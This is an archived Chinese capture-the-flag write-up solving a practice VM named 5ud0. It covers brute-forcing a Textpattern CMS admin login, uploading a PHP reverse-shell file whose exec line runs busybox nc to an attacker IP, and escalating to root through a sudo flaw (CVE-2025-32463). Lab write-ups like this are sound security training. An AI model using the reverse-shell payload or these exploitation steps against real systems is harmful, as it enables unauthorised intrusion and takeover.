---
title: 群友靶机之5ud0
author: cyl-love
blog_name: cyl 的知识库
blog_url: https://cyl-love.github.io/
source_url: https://cyl-love.github.io/posts/63247.html
published_at: '2025-12-24'
archived_at: '2027-01-01'
category: 04-vuln-research
tags: []
summary: Web 安全、CTF 与渗透测试学习笔记
license: 版权归原作者所有
content_hash: sha256:977429174509e30f631806bab0193d33feb9f2fe0d2aace4af26e98a4462b55d
---

> **原文标题**：群友靶机之5ud0
> **作者 / 博客**：cyl-love（[cyl 的知识库](https://cyl-love.github.io/)）
> **原文链接**：<https://cyl-love.github.io/posts/63247.html>
> **发布日期**：2025-12-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

获取靶机地址：https://maze-sec.com/

QQ群：`660930334`

# 配置：

```mysql
靶机用VirtualBox制作，VMware导入可能网卡不兼容
用户:todd 密码:qq660930334
1. 启动虚拟机时按`e`键进入GRUB编辑模式
2. 修改启动参数：将`ro`改为`rw single init=/bin/bash`
3. 按Ctrl+X启动进入单用户模式
vim /etc/network/interfaces
allow-hotplug ens33
iface ens33 inet dhcp

ip link set ens33 up
dhclient ens33
reboot -f
```

# 端口扫描

![image-20251220143840911](./images/01.webp)

```
80端口和22端口，80端口是一个Textpattern CMS，过去看看
```

# 80端口探测

```
访问一下显示无法访问，发现跳转到了textpattern.dsz
那就把放他到hosts当中
sudo vim /etc/hosts
192.168.44.153 textpattern.dsz
再次访问,可以正常访问了
```

![image-20251220143958603](./images/02.webp)

![image-20251220144637938](./images/03.webp)

# nday利用

```
搜索一下Textpattern CMS的历史漏洞发现有一个后台上传可以getshell的洞
```

![image-20251220150451611](./images/04.webp)

## 后台地址

![image-20251220144800880](./images/05.webp)

## 爆破账号密码

```
但是没有直接找到默认的账号密码,只能爆破账号密码了，常规从admin开始了
```

![image-20251220145214330](./images/06.webp)

![image-20251220145826674](./images/07.webp)

## 反弹shell

![image-20251220150549087](./images/08.webp)

```
在file上传php反弹文件
<?php
phpinfo();
exec("busybox nc 192.168.44.128 4444 -e bash");
?>
获得shell
```

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![image-20251220150724051](./images/09.webp)

# 权限提升

```
进来之后还是依旧的是看看有具有SUID权限的文件
find / -type f -perm -4000 2>/dev/null
```

![image-20251220151002753](./images/10.webp)

```
发现常规的bin下的sudo外，local下的bin也有一个sudo，靶机名字也叫5ud0，想着看看有没有sudo的nday，当然得先看看sudo的版本情况
```

![image-20251220151811676](./images/11.webp)

```
发现刚好满足存在漏洞的版本，尝试找相应的poc来尝试一下
```

![image-20251220151939749](./images/12.webp)

[CVE-2025-32463漏洞复现与分析-先知社区](https://xz.aliyun.com/news/18443)

[Sudo历史漏洞梳理【详细】_cve-2025-32462-CSDN博客](https://blog.csdn.net/2301_79518550/article/details/149391435)

```
分析想应的poc，要注意我们不是直接的sudo，要用/usr/bin/sudo
```

![image-20251220152330939](./images/13.webp)

依旧在文件上传哪里上传poc就好了

![image-20251220152819777](./images/14.webp)

```
然后给权限执行，随便输密码就能获得root了
```

![image-20251220153416851](./images/15.webp)

# 总结

```
经典cms的文件上传反弹shell，sudo的一个直接提权nday
```
